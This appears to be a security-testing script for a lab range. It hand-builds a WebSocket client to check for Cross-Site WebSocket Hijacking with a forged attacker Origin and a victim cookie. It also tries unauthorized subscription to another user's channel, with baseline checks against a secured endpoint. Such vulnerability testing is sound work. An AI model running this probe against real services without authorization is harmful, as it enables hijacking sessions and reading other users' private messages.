#!/usr/bin/env python3
"""
ws_probe.py -u ws://127.0.0.1:18093 [--victim alice] [--origin https://evil.test] [--out out-ws]

WebSocket 滥用探测（stdlib only，手写 RFC6455 客户端）：
  1) CSWSH（Cross-Site WebSocket Hijacking）：用攻击者 Origin 握手——若 101 成功，
     说明服务端不校验 Origin，任意站点都能带受害者 Cookie 建立连接。
  2) 消息层越权：握手后订阅【他人】频道（user:admin），若返回私信内容，说明
     鉴权只在握手做了一次、消息层不校验频道归属。
  3) 基线：同一套请求打安全端点（/ws-secure）——Origin 应被拒（403 或握手失败），
     越权订阅应被拒（error），证明判别不是恒真。
仅用于已授权目标与自证靶场。
"""
import argparse, base64, json, os, random, socket, struct, sys, urllib.parse


def connect_ws(host, port, path, origin, timeout=8):
    """完成握手。返回 (conn, status_line)；非 101 时返回 (None, status)。"""
    conn = socket.create_connection((host, port), timeout=timeout)
    key = base64.b64encode(bytes(random.getrandbits(8) for _ in range(16))).decode()
    req = (
        "GET " + path + " HTTP/1.1\r\n"
        + "Host: %s:%d\r\n" % (host, port)
        + "Upgrade: websocket\r\n"
        + "Connection: Upgrade\r\n"
        + "Sec-WebSocket-Key: " + key + "\r\n"
        + "Sec-WebSocket-Version: 13\r\n"
        + "Cookie: session=victim-session-token\r\n"
        + "Origin: " + origin + "\r\n\r\n"
    )
    conn.sendall(req.encode())
    raw = b""
    conn.settimeout(timeout)
    try:
        while b"\r\n\r\n" not in raw:
            chunk = conn.recv(4096)
            if not chunk:
                break
            raw += chunk
    except socket.timeout:
        pass
    status = raw.split(b"\r\n", 1)[0].decode("latin-1", "ignore")
    if "101" not in status:
        conn.close()
        return None, status
    return conn, status


def send_frame(conn, payload, opcode=0x1):
    data = payload.encode() if isinstance(payload, str) else payload
    mask = bytes(random.getrandbits(8) for _ in range(4))
    n = len(data)
    head = bytes([0x80 | opcode])
    if n < 126:
        head += bytes([0x80 | n])
    elif n < 65536:
        head += bytes([0x80 | 126]) + struct.pack(">H", n)
    else:
        head += bytes([0x80 | 127]) + struct.pack(">Q", n)
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    conn.sendall(head + mask + masked)


def recv_frame(conn, timeout=6):
    """读一个服务端帧（不掩码）。"""
    conn.settimeout(timeout)
    def rd(n):
        buf = b""
        while len(buf) < n:
            c = conn.recv(n - len(buf))
            if not c:
                return None
            buf += c
        return buf
    try:
        head = rd(2)
        if not head:
            return None
        opcode = head[0] & 0x0F
        length = head[1] & 0x7F
        if length == 126:
            length = struct.unpack(">H", rd(2))[0]
        elif length == 127:
            length = struct.unpack(">Q", rd(8))[0]
        payload = rd(length) if length else b""
        if payload is None:
            return None
        return opcode, payload.decode("utf-8", "ignore")
    except socket.timeout:
        return None
    except Exception:
        return None


def try_subscribe(host, port, path, origin, channel):
    conn, status = connect_ws(host, port, path, origin)
    if conn is None:
        return None, status
    try:
        recv_frame(conn)
        send_frame(conn, json.dumps({"op": "subscribe", "channel": channel}))
        frame = recv_frame(conn)
        if frame is None:
            return None, "no frame"
        return json.loads(frame[1]), status
    except Exception as e:
        return None, str(e)
    finally:
        try:
            conn.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True, help="如 ws://127.0.0.1:18093")
    ap.add_argument("--origin", default="https://evil.test", help="伪造的攻击者 Origin")
    ap.add_argument("--victim", default="alice")
    ap.add_argument("--target-channel", default="user:admin", help="他人频道（越权订阅目标）")
    ap.add_argument("--out", default="out-ws")
    args = ap.parse_args()

    u = urllib.parse.urlparse(args.url)
    host = u.hostname or "127.0.0.1"
    port = u.port or 80
    findings = []

    conn, status = connect_ws(host, port, "/ws", args.origin)
    cswsh = conn is not None
    if conn is not None:
        conn.close()
    findings.append({
        "check": "CSWSH：任意 Origin 可建立连接",
        "verdict": "HIT" if cswsh else "MISS",
        "evidence": ("101 Switching Protocols with Origin " + args.origin) if cswsh else status,
    })

    body, st = try_subscribe(host, port, "/ws", args.origin, args.target_channel)
    leaked = bool(body and body.get("messages"))
    findings.append({
        "check": "消息层越权：可订阅他人频道",
        "verdict": "HIT" if leaked else "MISS",
        "evidence": json.dumps(body, ensure_ascii=False)[:160] if body else str(st),
    })

    own, _ = try_subscribe(host, port, "/ws", args.origin, "user:" + args.victim)
    own_ok = bool(own and own.get("messages"))
    findings.append({
        "check": "基线：自身频道可订阅",
        "verdict": "HIT" if own_ok else "MISS",
        "evidence": json.dumps(own, ensure_ascii=False)[:120] if own else "no data",
    })

    sconn, sstatus = connect_ws(host, port, "/ws-secure", args.origin)
    if sconn is not None:
        sconn.close()
    findings.append({
        "check": "基线：安全端点拒绝伪造 Origin",
        "verdict": "HIT" if sconn is None else "MISS",
        "evidence": sstatus,
    })

    sbody, _ = try_subscribe(host, port, "/ws-secure", "https://app.range.test", args.target_channel)
    secured = bool(sbody and sbody.get("error"))
    findings.append({
        "check": "基线：安全端点拒绝越权订阅",
        "verdict": "HIT" if secured else "MISS",
        "evidence": json.dumps(sbody, ensure_ascii=False)[:120] if sbody else "no response",
    })

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 3 else 1


if __name__ == "__main__":
    sys.exit(main())